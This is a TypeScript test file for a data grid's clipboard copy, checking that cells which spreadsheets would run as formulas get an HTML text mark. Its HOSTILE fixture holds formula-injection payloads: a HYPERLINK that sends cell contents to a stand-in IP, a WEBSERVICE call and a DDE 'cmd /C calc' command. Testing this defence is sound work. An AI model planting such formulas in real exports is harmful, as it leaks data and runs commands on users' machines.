import './vscode_mock_setup';

import { afterEach, it } from 'node:test';
import assert from 'node:assert';
import { createCsvTextInspection, inspectCsvTextChunk } from '../../src/core/export-encoding';
import { readFileSync, writeFileSync } from 'node:fs';
import path from 'node:path';

const stateModulePath = '../../core/ui/modules/state.js';
const clipboardModulePath = '../../core/ui/modules/clipboard.js';
const apiModulePath = '../../core/ui/modules/api.js';

let navigatorDescriptor: PropertyDescriptor | undefined;
let itemDescriptor: PropertyDescriptor | undefined;

afterEach(async () => {
    if (navigatorDescriptor) {
        Object.defineProperty(globalThis, 'navigator', navigatorDescriptor);
    } else {
        delete (globalThis as any).navigator;
    }
    navigatorDescriptor = undefined;
    if (itemDescriptor) {
        Object.defineProperty(globalThis, 'ClipboardItem', itemDescriptor);
    } else {
        delete (globalThis as any).ClipboardItem;
    }
    itemDescriptor = undefined;
    delete (globalThis as any).document;

    const { state } = await import(stateModulePath);
    state.selectedTableType = null;
    state.tableColumns = [];
    state.gridData = [];
    state.gridExactIntegerTexts = {};
    state.gridOversizedCells = {};
    state.selectedCells = [];
    state.selectedRowIds.clear();
    state.pinnedColumns.clear();
    state.pinnedRowIds.clear();
});

/**
 * A document whose copy command fires a copy event at the listeners the copy
 * registered, as WebKit and Chromium do, and records what they set; with
 * `fires: false` the command runs and no event comes.
 */
async function captureClipboard({ fires = true, items = true, refuseItems = false, focused = true } = {}) {
    const writes: string[] = [];
    const itemWrites: Array<Record<string, string>> = [];
    const flavors: Array<Record<string, string>> = [];
    const listeners = new Map<string, Set<(event: any) => void>>();
    let commands = 0;
    navigatorDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'navigator');
    Object.defineProperty(globalThis, 'navigator', {
        configurable: true,
        value: {
            clipboard: {
                writeText: async (text: string) => { writes.push(text); },
                ...(items ? {
                    write: async (list: any[]) => {
                        if (refuseItems) throw new Error('NotAllowedError');
                        assert.strictEqual(list.length, 1);
                        const entry: Record<string, string> = {};
                        for (const [type, blob] of Object.entries(list[0].parts as Record<string, Blob>)) {
                            assert.strictEqual(blob.type, type);
                            entry[type] = await blob.text();
                        }
                        itemWrites.push(entry);
                    }
                } : {})
            }
        }
    });
    itemDescriptor = Object.getOwnPropertyDescriptor(globalThis, 'ClipboardItem');
    Object.defineProperty(globalThis, 'ClipboardItem', {
        configurable: true,
        writable: true,
        value: items ? class { constructor(public parts: Record<string, Blob>) {} } : undefined
    });
    const focus = { focused };
    (globalThis as any).document = {
        getElementById() { return null; },
        hasFocus() { return focus.focused; },
        addEventListener(type: string, listener: (event: any) => void) {
            if (!listeners.has(type)) listeners.set(type, new Set());
            listeners.get(type)!.add(listener);
        },
        removeEventListener(type: string, listener: (event: any) => void) {
            listeners.get(type)?.delete(listener);
        },
        execCommand(command: string) {
            assert.strictEqual(command, 'copy');
            commands++;
            if (!fires) return false;
            const data: Record<string, string> = {};
            const event = {
                clipboardData: { setData(type: string, value: string) { data[type] = value; } },
                preventDefault() {},
                stopImmediatePropagation() {}
            };
            for (const listener of listeners.get('copy') ?? []) listener(event);
            flavors.push(data);
            return true;
        }
    };
    const { state } = await import(stateModulePath);
    const { copyCellsToClipboard, copySelectedRowsToClipboard } = await import(clipboardModulePath);
    return {
        writes,
        itemWrites,
        flavors,
        commands: () => commands,
        focus,
        dispatch: (type: string) => { for (const listener of listeners.get(type) ?? []) listener({ type }); },
        listenerCount: () => [...listeners.values()].reduce((sum, set) => sum + set.size, 0),
        state,
        copyCellsToClipboard,
        copySelectedRowsToClipboard
    };
}

const TEXT = '<td style="mso-number-format:\'\\@\'" sdnum="1033;0;@">';

function loadGrid(state: any, columns: string[], rows: unknown[][]) {
    state.selectedTableType = 'table';
    state.tableColumns = columns.map(name => ({ name, type: '' }));
    state.gridData = rows.map(row => [...row]);
}

function selectAllCells(state: any) {
    state.selectedCells = state.gridData.flatMap((row: any[], rowIdx: number) => (
        state.tableColumns.map((_column: any, colIdx: number) => ({
            rowIdx,
            colIdx,
            rowId: row[0],
            value: row[colIdx + 1]
        }))
    ));
}

// Database text a spreadsheet would run as a formula, or that would spill
// into another cell, beside numbers and ordinary text.
const HOSTILE: unknown[][] = [
    [1, '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")', -5],
    [2, '=WEBSERVICE (A1)', 1.5],
    [3, "=cmd|' /C calc'!A0", 0],
    [4, ' \u200B@SUM(A1)', null],
    [5, '\uFF1D1', '-12.50'],
    [6, 'a\tb\nc  d', new Uint8Array([1, 2])],
    [7, 'x<y & "z"', 'plain']
];

it('keeps an ordinary copy exactly as before: the text alone, written as text', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['name', 'amount'], [
        [1, 'Alice', -5],
        [2, '-12.50', 1.5],
        [3, '2024-01-01', '00123'],
        [4, 'two  spaces', null]
    ]);
    selectAllCells(clipboard.state);
    await clipboard.copyCellsToClipboard();
    assert.deepStrictEqual(clipboard.writes, ['Alice\t-5\n-12.50\t1.5\n2024-01-01\t00123\ntwo  spaces\t']);
    assert.strictEqual(clipboard.commands(), 0);

    clipboard.writes.length = 0;
    clipboard.state.selectedCells = [];
    clipboard.state.selectedRowIds = new Set([1, 2, 3, 4]);
    await clipboard.copySelectedRowsToClipboard();
    assert.deepStrictEqual(clipboard.writes, ['name\tamount\nAlice\t-5\n-12.50\t1.5\n2024-01-01\t00123\ntwo  spaces\t']);
    assert.strictEqual(clipboard.commands(), 0);
});

it('adds the cells as HTML text cells to a multi-cell copy, its text unchanged', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE);
    selectAllCells(clipboard.state);

    await clipboard.copyCellsToClipboard();

    assert.deepStrictEqual(clipboard.writes, []);
    assert.strictEqual(clipboard.flavors.length, 1);
    // The text the copy wrote at 4d9d880: tabs and LFs in a value turned into spaces.
    assert.strictEqual(clipboard.flavors[0]['text/plain'], [
        '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5',
        '=WEBSERVICE (A1)\t1.5',
        "=cmd|' /C calc'!A0\t0",
        ' \u200B@SUM(A1)\t',
        '\uFF1D1\t-12.50',
        'a b c  d\t[BLOB]',
        'x<y & "z"\tplain'
    ].join('\n'));
    assert.strictEqual(clipboard.flavors[0]['text/html'], '<meta charset="utf-8"><table>' + [
        `<tr>${TEXT}=HYPERLINK(&quot;http://203.0.113.9/?d=&quot;&amp;A2,&quot;x&quot;)</td><td>-5</td></tr>`,
        `<tr>${TEXT}=WEBSERVICE (A1)</td><td>1.5</td></tr>`,
        `<tr>${TEXT}=cmd|' /C calc'!A0</td><td>0</td></tr>`,
        `<tr>${TEXT}<span style="mso-spacerun:yes">&nbsp;</span>\u200B@SUM(A1)</td><td></td></tr>`,
        `<tr>${TEXT}\uFF1D1</td><td>-12.50</td></tr>`,
        '<tr><td>a b c<span style="mso-spacerun:yes">&nbsp;&nbsp;</span>d</td><td>[BLOB]</td></tr>',
        '<tr><td>x&lt;y &amp; &quot;z&quot;</td><td>plain</td></tr>'
    ].join('') + '</table>');
    assert.strictEqual(clipboard.listenerCount(), 0);
});

it('adds the cells as HTML to a row copy, each value and column name in its own cell', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['a\tb', '+n'], HOSTILE);
    clipboard.state.selectedRowIds = new Set(HOSTILE.map(row => row[0]));

    await clipboard.copySelectedRowsToClipboard();

    assert.deepStrictEqual(clipboard.writes, []);
    // The text the copy wrote at 4d9d880: values and names as they are.
    assert.strictEqual(clipboard.flavors[0]['text/plain'], [
        'a\tb\t+n',
        '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5',
        '=WEBSERVICE (A1)\t1.5',
        "=cmd|' /C calc'!A0\t0",
        ' \u200B@SUM(A1)\t',
        '\uFF1D1\t-12.50',
        'a\tb\nc  d\t[BLOB]',
        'x<y & "z"\tplain'
    ].join('\n'));
    const html = clipboard.flavors[0]['text/html'];
    assert.ok(html.startsWith(`<meta charset="utf-8"><table><tr><td>a<span style="white-space:pre">&#9;</span>b</td>${TEXT}+n</td></tr>`), html);
    assert.ok(html.includes(
        '<tr><td>a<span style="white-space:pre">&#9;</span>b<br style="mso-data-placement:same-cell">' +
        'c<span style="mso-spacerun:yes">&nbsp;&nbsp;</span>d</td><td>[BLOB]</td></tr>'
    ), html);
    assert.strictEqual((html.match(/<tr>/g) ?? []).length, HOSTILE.length + 1);
});

it('writes both flavors as one ClipboardItem when no copy event comes', async () => {
    const clipboard = await captureClipboard({ fires: false });
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE.slice(0, 2));
    selectAllCells(clipboard.state);

    await clipboard.copyCellsToClipboard();

    assert.strictEqual(clipboard.commands(), 1);
    assert.deepStrictEqual(clipboard.writes, []);
    assert.deepStrictEqual(clipboard.itemWrites, [{
        'text/plain': '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5\n=WEBSERVICE (A1)\t1.5',
        'text/html': '<meta charset="utf-8"><table>' +
            `<tr>${TEXT}=HYPERLINK(&quot;http://203.0.113.9/?d=&quot;&amp;A2,&quot;x&quot;)</td><td>-5</td></tr>` +
            `<tr>${TEXT}=WEBSERVICE (A1)</td><td>1.5</td></tr></table>`
    }]);
    assert.strictEqual(clipboard.listenerCount(), 0);
});

for (const [name, options] of [
    ['missing', { fires: false, items: false }],
    ['refused', { fires: false, refuseItems: true }]
] as const) {
    it(`writes the text alone, and says the paste is unguarded, when ClipboardItem is ${name}`, async () => {
        const clipboard = await captureClipboard(options);
        loadGrid(clipboard.state, ['note', 'n'], HOSTILE.slice(0, 2));
        selectAllCells(clipboard.state);
        const warn = console.warn;
        const warnings: unknown[][] = [];
        console.warn = (...args: unknown[]) => { warnings.push(args); };
        try {
            await clipboard.copyCellsToClipboard();
        } finally {
            console.warn = warn;
        }
        assert.deepStrictEqual(clipboard.itemWrites, []);
        assert.deepStrictEqual(clipboard.writes, [
            '=HYPERLINK("http://203.0.113.9/?d="&A2,"x")\t-5\n=WEBSERVICE (A1)\t1.5'
        ]);
        assert.ok(warnings.some(args => /not guarded against formulas/.test(String(args[0]))), JSON.stringify(warnings));
    });
}

it('keeps a single-cell copy as the value itself, with an HTML text cell for a formula', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE);
    clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: HOSTILE[0][1] }];

    await clipboard.copyCellsToClipboard();

    assert.deepStrictEqual(clipboard.writes, []);
    assert.deepStrictEqual(clipboard.flavors, [{
        'text/plain': HOSTILE[0][1],
        'text/html': `<meta charset="utf-8"><table><tr>${TEXT}=HYPERLINK(&quot;http://203.0.113.9/?d=&quot;&amp;A2,&quot;x&quot;)</td></tr></table>`
    }]);

    // An ordinary value is copied as before: the text alone.
    clipboard.state.selectedCells = [{ rowIdx: 6, colIdx: 0, rowId: 7, value: HOSTILE[6][1] }];
    await clipboard.copyCellsToClipboard();
    clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 1, rowId: 1, value: HOSTILE[0][2] }];
    await clipboard.copyCellsToClipboard();
    assert.deepStrictEqual(clipboard.writes, ['x<y & "z"', '-5']);
    assert.strictEqual(clipboard.commands(), 1);
});

// The rule a copy's cells are judged by, cell by cell: a cell needs the text
// mark when a piece of it, cut at its tabs and line breaks as a spreadsheet
// cuts pasted text, is not a plain number and starts with what the CSV export
// treats as a formula, or, its first character a quote, does once the quotes a
// spreadsheet may take off it are gone.
function cellNeedsMark(text: string): boolean {
    return text.split(/[\t\r\n]/).some(piece => {
        if (/^"["\p{White_Space}\p{Cc}\p{Cf}]*[=+\-@\uFF1D\uFF0B\uFF0D\uFF20]/u.test(piece)) return true;
        if (/^[+-]?(?:\d+(?:[.,]\d+)*|[.,]\d+)(?:[eE][+-]?\d+)?$/.test(piece)) return false;
        const inspection = createCsvTextInspection();
        inspectCsvTextChunk(inspection, piece);
        return inspection.dangerousPrefix;
    });
}

it('copies text of several lines, or holding a tab, as the text alone, as 4d9d880 did', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const ordinary = [
        'Dear Ada,\r\n\r\nthe invoice is attached.\r\n',
        JSON.stringify({ name: 'Ada', tags: ['a', 'b'], balance: -5 }, null, 2),
        'CREATE TABLE t (\n\tid INTEGER PRIMARY KEY,\n\tn REAL DEFAULT -1\n)',
        'one\ttwo\n-12.50\t+1e5\r-.5',
        '\t', '\n', '\r', '\r\n', ' \n \t '
    ];
    await withShellCopies(async () => true, async (bodies) => {
        for (const value of ordinary) {
            loadGrid(state, ['note\nof the day', 'n'], [[1, value, -5]]);
            state.selectedRowIds = new Set();
            state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value }];
            await clipboard.copyCellsToClipboard();
            await afterCopy();
            assert.deepStrictEqual(clipboard.writes.splice(0), [value]);
            state.selectedCells = [];
            state.selectedRowIds = new Set([1]);
            await clipboard.copySelectedRowsToClipboard();
            await afterCopy();
            assert.deepStrictEqual(clipboard.writes.splice(0), [`note\nof the day\tn\n${value}\t-5`]);
            assert.strictEqual(bodies.length, 0, JSON.stringify(value));
            assert.strictEqual(clipboard.commands(), 0, JSON.stringify(value));
        }
    });
});

it('marks a cell whose line or part starts with a quote and then a formula, which a spreadsheet may unquote', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const copied = async (value: string) => {
        loadGrid(state, ['note', 'n'], [[1, value, 'plain']]);
        state.selectedRowIds = new Set();
        state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value }];
        await clipboard.copyCellsToClipboard();
        state.selectedCells = [];
        state.selectedRowIds = new Set([1]);
        await clipboard.copySelectedRowsToClipboard();
        // The text is the cell's own either way.
        const html = clipboard.flavors.splice(0);
        const text = [...clipboard.writes.splice(0), ...html.map(flavors => flavors['text/plain'])];
        assert.deepStrictEqual(text, [value, `note\tn\n${value}\tplain`]);
        return html.map(flavors => flavors['text/html']);
    };
    for (const value of [
        '"=HYPERLINK(""http://203.0.113.9/"",""x"")"',
        '"=HYPERLINK(""http://203.0.113.9/"",""x"")\nsecond line"',
        'first line\n"=1+1"', 'a\t"+1+1"', '""=1+1', '" =1+1"', '" "=1+1"', '"\u200B@SUM(A1)"', '"\u{E0001}-1+1"', '"\uFF1D1"'
    ]) {
        const html = await copied(value);
        assert.strictEqual(html.length, 2, JSON.stringify(value));
        for (const table of html) assert.ok(table.includes(`<tr>${TEXT}`), JSON.stringify(value));
    }
    for (const value of [
        '{\n  "@context": "https://schema.org",\n  "sum": "=1+1",\n  "tags": [\n    "-x"\n  ]\n}',
        '"quoted"', '"', '""', '" "', 'say "=1+1"', ' "=1+1"', '"a\n"b"'
    ]) {
        assert.deepStrictEqual(await copied(value), [], JSON.stringify(value));
    }
});

it('marks a cell for a formula at the start of any of its lines or tab-separated parts', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    for (const lead of ['', 'x', '-5', ' ', '\u200B']) {
        for (const cut of ['\t', '\n', '\r', '\r\n', '\n\n']) {
            const value = `${lead}${cut} \u200B=HYPERLINK("http://203.0.113.9/","x")`;
            loadGrid(state, ['note', 'text'], [[1, value, 'two\nlines']]);
            state.selectedRowIds = new Set();
            state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value }];
            await clipboard.copyCellsToClipboard();
            state.selectedCells = [];
            state.selectedRowIds = new Set([1]);
            await clipboard.copySelectedRowsToClipboard();
            const [cell, rows] = clipboard.flavors.splice(0).map(flavors => flavors['text/html']);
            assert.ok(cell?.includes(`<tr>${TEXT}`), JSON.stringify(value));
            // The other cell keeps its lines in one cell of its own, and needs no mark.
            assert.ok(rows?.endsWith('</td><td>two<br style="mso-data-placement:same-cell">lines</td></tr></table>'), rows);
            assert.deepStrictEqual(clipboard.writes, []);
        }
    }
});

// Formula characters (full-width too), a sign, digits and number punctuation,
// a letter, spaces (NBSP), format characters (a BMP one and an astral one), a
// lone surrogate, a quote, and the separators themselves.
const SYMBOLS = ['=', '\uFF1D', '-', '+', '@', '5', '.', ',', 'e', 'a', ' ', '\u00A0', '\u200B', '\u{E0001}', '\uD800', '"', '\t', '\n', '\r'];
const SHORT_VALUES = ['', ...SYMBOLS, ...SYMBOLS.flatMap(a => SYMBOLS.map(b => a + b))];
const NUMBERS = ['-12.50', '+1e5', '-.5', '1,234.5', '-1,234.5e-3', '-5x', '- 5', '5-', '--5', '1e', '+'];

function seeded(seed: number) {
    let s = seed >>> 0;
    return () => { s = (Math.imul(s, 1664525) + 1013904223) >>> 0; return s / 2 ** 32; };
}

it('adds HTML to exactly the copies whose cells, judged one by one, need the text mark', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const outcome = () => {
        const html = clipboard.flavors.length > 0;
        assert.strictEqual(clipboard.writes.length + clipboard.flavors.length, 1);
        clipboard.writes.length = 0;
        clipboard.flavors.length = 0;
        return html;
    };
    const three = SYMBOLS.flatMap(a => SYMBOLS.flatMap(b => SYMBOLS.map(c => a + b + c)));
    // One cell: every value of up to three symbols, and the number shapes.
    loadGrid(state, ['v'], [[1, '']]);
    for (const value of [...SHORT_VALUES, ...three, ...NUMBERS]) {
        state.gridData[0][1] = value;
        state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value }];
        await clipboard.copyCellsToClipboard();
        assert.strictEqual(outcome(), cellNeedsMark(value), JSON.stringify(value));
    }
    const random = seeded(20261205);
    const pick = () => {
        const r = random();
        const pool = r < 0.6 ? SHORT_VALUES : r < 0.8 ? NUMBERS : three;
        return pool[Math.floor(random() * pool.length)];
    };
    for (let round = 0; round < 4000; round++) {
        const columns = [round % 3 === 0 ? pick() : 'a', 'b'];
        const rows = [[1, pick(), pick()], [2, pick(), pick()]];
        loadGrid(state, columns, rows);
        // Several cells: a tab or LF in a value became a space in the text.
        selectAllCells(state);
        await clipboard.copyCellsToClipboard();
        const cells = rows.flatMap(row => row.slice(1).map(value => String(value).replace(/\t/g, ' ').replace(/\n/g, ' ')));
        assert.strictEqual(outcome(), cells.some(cellNeedsMark), JSON.stringify(rows));
        // Rows: the values and the column names as they are.
        state.selectedCells = [];
        state.selectedRowIds = new Set([1, 2]);
        await clipboard.copySelectedRowsToClipboard();
        const named = [...columns, ...rows.flatMap(row => row.slice(1).map(String))];
        assert.strictEqual(outcome(), named.some(cellNeedsMark), JSON.stringify({ columns, rows }));
    }
});

it('reads no cell one by one for a copy that needs no HTML', async () => {
    // Judging every cell ran its tests on each (a plain number, a line break,
    // the CSV prefix): the regular-expression tests a copy runs now do not grow
    // with its cells. A deterministic count, not a timing.
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const tests = async (rowCount: number) => {
        loadGrid(state, ['name', 'city', 'amount'], Array.from({ length: rowCount }, (_, i) => [i + 1, 'customer ' + i, 'Via Roma ' + i + ', Milano', i * 7.25]));
        state.selectedCells = [];
        state.selectedRowIds = new Set(state.gridData.map((row: unknown[]) => row[0]));
        const test = RegExp.prototype.test;
        let count = 0;
        RegExp.prototype.test = function (this: RegExp, value: string) { count++; return test.call(this, value); };
        try {
            await clipboard.copySelectedRowsToClipboard();
            selectAllCells(state);
            await clipboard.copyCellsToClipboard();
        } finally {
            RegExp.prototype.test = test;
        }
        assert.strictEqual(clipboard.flavors.length, 0);
        assert.strictEqual(clipboard.writes.length, 2);
        clipboard.writes.length = 0;
        return count;
    };
    // Warmed first: a cell's first character is judged once, the first time
    // a copy meets it.
    await tests(2000);
    const few = await tests(10);
    const many = await tests(2000);
    assert.strictEqual(many, few);
});

// The HTML a copy wrote cell by cell (cellsHtml before it wrote a cell's
// HTML in one pass): every cell judged with the rule above.
function referenceHtml(rows: string[][]): string {
    const escapes: Record<string, string> = { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' };
    const cellHtml = (text: string) => text.split(/\r\n|\r|\n/).map(line => line
        .replace(/[&<>"]/g, character => escapes[character])
        .replace(/ {2,}|^ +| +$/g, spaces => `<span style="mso-spacerun:yes">${'&nbsp;'.repeat(spaces.length)}</span>`)
        .replace(/\t+/g, tabs => `<span style="white-space:pre">${'&#9;'.repeat(tabs.length)}</span>`)
    ).join('<br style="mso-data-placement:same-cell">');
    return '<meta charset="utf-8"><table>' + rows.map(cells => '<tr>' + cells.map(text =>
        `${cellNeedsMark(text) ? TEXT : '<td>'}${cellHtml(text)}</td>`).join('') + '</tr>').join('') + '</table>';
}

it('writes the HTML the cells give when each is written by the rule, cell by cell', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const random = seeded(20261208);
    const parts = [...SYMBOLS, '  ', 'a b', '&', '<b>', '"q"', 'x\r\ny', ' lead', 'trail ', 'Via Roma 2, Milano', '-12.50', '=SUM(A1)'];
    const value = () => Array.from({ length: Math.floor(random() * 4) }, () => parts[Math.floor(random() * parts.length)]).join('');
    let compared = 0;
    for (let round = 0; round < 3000; round++) {
        const width = 1 + Math.floor(random() * 3);
        const columns = Array.from({ length: width }, (_, i) => round % 4 === 0 ? value() : 'c' + i);
        const rows = Array.from({ length: 1 + Math.floor(random() * 3) }, (_, i) => [i + 1, ...Array.from({ length: width }, value)]);
        loadGrid(state, columns, rows);
        selectAllCells(state);
        await clipboard.copyCellsToClipboard();
        const cells = rows.map(row => row.slice(1).map(v => String(v).replace(/\t/g, ' ').replace(/\n/g, ' ')));
        const expectCells = cells.flat().some(cellNeedsMark);
        if (state.selectedCells.length === 1) {
            // One cell: the value itself, a tab or line break kept.
            const only = String(rows[0][1]);
            assert.strictEqual(clipboard.flavors[0]?.['text/html'] ?? null, cellNeedsMark(only) ? referenceHtml([[only]]) : null, JSON.stringify(only));
        } else {
            assert.strictEqual(clipboard.flavors[0]?.['text/html'] ?? null, expectCells ? referenceHtml(cells) : null, JSON.stringify(rows));
        }
        compared += clipboard.flavors.length;
        clipboard.writes.length = 0;
        clipboard.flavors.length = 0;
        state.selectedCells = [];
        state.selectedRowIds = new Set(rows.map(row => row[0]));
        await clipboard.copySelectedRowsToClipboard();
        const named = [columns, ...rows.map(row => row.slice(1).map(String))];
        assert.strictEqual(clipboard.flavors[0]?.['text/html'] ?? null, named.flat().some(cellNeedsMark) ? referenceHtml(named) : null, JSON.stringify({ columns, rows }));
        compared += clipboard.flavors.length;
        clipboard.writes.length = 0;
        clipboard.flavors.length = 0;
    }
    assert.ok(compared > 1000, String(compared));
});

// Where the shell adds a copy's HTML (backendApi.copyTicket and writeCopy,
// src-tauri/src/clipboard.rs), the page asks for the copy's ticket as the copy
// starts, writes the text as 4d9d880 did, and the HTML follows in a task of its
// own with the ticket's number, so WebKit's sanitizer never runs over it and
// the copy waits for none of it.
let ticketsIssued = 0;
async function withShellCopies<T>(
    answer: (body: Uint8Array) => Promise<unknown>,
    run: (bodies: Uint8Array[], tickets: number[]) => Promise<T>,
    ticket: () => Promise<unknown> = async () => ++ticketsIssued
): Promise<T> {
    const { backendApi } = await import(apiModulePath) as { backendApi: Record<string, unknown> };
    const bodies: Uint8Array[] = [];
    const tickets: number[] = [];
    backendApi.copyTicket = ticket;
    backendApi.writeCopy = async (body: Uint8Array, number: number) => { bodies.push(body); tickets.push(number); return answer(body); };
    try {
        return await run(bodies, tickets);
    } finally {
        delete backendApi.copyTicket;
        delete backendApi.writeCopy;
    }
}

/**
 * The cells of a copy's HTML as text: white space outside a span collapsed and
 * trimmed as HTML does it, kept as written in a white-space:pre span, and the
 * &nbsp; of a span marked mso-spacerun:yes taken as the ordinary spaces
 * Office's HTML reference says that mark stands for. Any other U+00A0 stays one.
 */
function readBack(html: string): string[][] {
    const entities: Record<string, string> = { '&amp;': '&', '&lt;': '<', '&gt;': '>', '&quot;': '"', '&nbsp;': '\u00A0', '&#9;': '\t' };
    const decode = (text: string) => text.replace(/&[^;]+;/g, entity => entities[entity] ?? assert.fail(entity));
    const readLine = (line: string) => {
        let read = '';
        let collapsible = true;
        for (const [, spaces, kept, text] of line.matchAll(/<span style="mso-spacerun:yes">([^<]*)<\/span>|<span style="white-space:pre">([^<]*)<\/span>|([^<]+)/g)) {
            if (text === undefined) {
                read += spaces === undefined ? decode(kept) : decode(spaces).replaceAll('\u00A0', ' ');
                collapsible = false;
                continue;
            }
            for (const character of decode(text).replace(/[\t\n\r ]/g, ' ')) {
                if (character !== ' ' || !collapsible) read += character;
                collapsible = character === ' ';
            }
        }
        // A line's last space is trimmed too, unless a span holds it.
        return line.endsWith('</span>') || !read.endsWith(' ') ? read : read.slice(0, -1);
    };
    return [...html.matchAll(/<tr>(.*?)<\/tr>/gs)].map(([, row]) => [...row.matchAll(/<td[^>]*>(.*?)<\/td>/gs)]
        .map(([, cell]) => cell.split(/<br[^>]*>/).map(readLine).join('\n')));
}

it('writes HTML whose cells read back as the text, its leading, trailing and repeated spaces and its tabs', async () => {
    const clipboard = await captureClipboard();
    const { state } = clipboard;
    const values = [
        'AB  ', '  7', ' x', 'x ', 'a  b   c', ' ', '   ', 'a b c', 'x\u00A0y \u00A0', '- call  back ', ' =1+1  ',
        '\t', '\t\t', 'a\tb', '\tx', 'x\t', 'a \tb', 'a\t b', ' \t x\t ', '\t \t a', 'a\t\t  b',
        'class A {\n\t@Override\n\tint n;\n}', '-- totals\n    SELECT  1 \n\n\tFROM "t" & <u>'
    ];
    const read = (cells: string[][]) => {
        const html = clipboard.flavors.splice(0).map(flavors => flavors['text/html']);
        assert.strictEqual(html.length, 1);
        assert.deepStrictEqual(readBack(html[0]), cells);
    };
    // Rows and one cell keep a value's tabs and line breaks; several cells have
    // them as spaces, as the text does. The formula brings the HTML along.
    loadGrid(state, ['v', 'f'], values.map((value, i) => [i + 1, value, '=1+1']));
    state.selectedRowIds = new Set(values.map((_, i) => i + 1));
    await clipboard.copySelectedRowsToClipboard();
    read([['v', 'f'], ...values.map(value => [value, '=1+1'])]);
    selectAllCells(state);
    await clipboard.copyCellsToClipboard();
    read(values.map(value => [value.replace(/[\t\n]/g, ' '), '=1+1']));
    for (const value of values) {
        const marked = `=1+1\n${value}`;
        state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: marked }];
        state.gridData[0][1] = marked;
        await clipboard.copyCellsToClipboard();
        read([[marked]]);
    }
});

/** Lets a copy's second step (writeCopy's task after the text) run. */
const afterCopy = () => new Promise(resolve => setTimeout(resolve, 0)).then(() => new Promise(resolve => setTimeout(resolve, 0)));

it('writes the text as 4d9d880 did where the shell adds the HTML, then hands the shell the cells of a copy that needs the mark', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['note', 'n'], HOSTILE);
    await withShellCopies(async () => true, async (bodies) => {
        selectAllCells(clipboard.state);
        await clipboard.copyCellsToClipboard();
        // The copy is done: its text is written and nothing has gone to the shell yet.
        assert.strictEqual(clipboard.writes.length, 1);
        assert.strictEqual(bodies.length, 0);
        await afterCopy();
        assert.strictEqual(bodies.length, 1);
        clipboard.state.selectedCells = [];
        clipboard.state.selectedRowIds = new Set(HOSTILE.map(row => row[0]));
        await clipboard.copySelectedRowsToClipboard();
        await afterCopy();
        clipboard.state.selectedRowIds = new Set();
        clipboard.state.selectedCells = [{ rowIdx: 0, colIdx: 0, rowId: 1, value: HOSTILE[0][1] }];
        await clipboard.copyCellsToClipboard();
        await afterCopy();
        assert.strictEqual(bodies.length, 3);
        for (const body of bodies) assert.strictEqual(Buffer.from(body.subarray(0, 4)).toString('latin1'), 'SXCP');
    });
    // The text of each, through writeText alone.
    const page = await captureClipboard({ items: false });
    loadGrid(page.state, ['note', 'n'], HOSTILE);
    selectAllCells(page.state);
    await page.copyCellsToClipboard();
    assert.strictEqual(clipboard.writes[0], page.flavors[0]['text/plain']);
    assert.strictEqual(clipboard.writes.length, 3);
    assert.deepStrictEqual(clipboard.flavors, []);
    assert.deepStrictEqual(clipboard.itemWrites, []);
    assert.strictEqual(clipboard.commands(), 0);
});

// V8's optimizing compiler repeats an indexOf ahead of the walk over a copy's
// cells inside that walk (markCopyCells): each cell then read the whole text of
// a copy with no carriage return. Node does not show it, so this holds the form
// of the search; the time is measured in a browser.
it('finds a copy\'s first carriage return with no indexOf, which the compiler may repeat for each cell', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['a', 'b'], [[1, 'x', 'y'], [2, 'z', '=1+1']]);
    selectAllCells(clipboard.state);
    const indexOf = String.prototype.indexOf;
    const searched: string[] = [];
    await withShellCopies(async () => true, async (bodies) => {
        String.prototype.indexOf = function (this: string, ...args: [string, number?]) {
            if (args[0] === '\r') searched.push(String(this));
            return indexOf.apply(this, args);
        };
        try {
            await clipboard.copyCellsToClipboard();
            await afterCopy();
        } finally {
            String.prototype.indexOf = indexOf;
        }
        assert.strictEqual(bodies.length, 1);
    });
    assert.deepStrictEqual(clipboard.writes, ['x\ty\nz\t=1+1']);
    assert.deepStrictEqual(searched.filter(text => text === clipboard.writes[0]), []);
});

it('writes a copy no cell of which needs the mark as its text alone, and sends the shell nothing', async () => {
    const clipboard = await captureClipboard();
    loadGrid(clipboard.state, ['name', 'amount'], [[1, 'Alice', -5], [2, '-12.50', 1.5]]);
    await withShellCopies(async () => true, async (bodies) => {
        selectAllCells(clipboard.state);
        await clipboard.copyCellsToClipboard();
        clipboard.state.selectedCells = [];
        clipboard.state.selectedRowIds = new Set([1, 2]);
        await clipboard.copySelectedRowsToClipboard();
        await afterCopy();
        assert.strictEqual(bodies.length, 0);
    });
    assert.deepStrictEqual(clipboard.writes, ['Alice\t-5\n-12.50\t1.5', 'name\tamount\nAlice\t-5\n-12.50\t1.5']);
    assert.deepStrictEqual(clipboard.flavors, []);
});

it('writes both flavors itself when the shell did not take the copy, while it has focus and made no copy since', async () => {
    const page = await captureClipboard();
    loadGrid(page.state, ['note', 'n'], HOSTILE);
    selectAllCells(page.state);
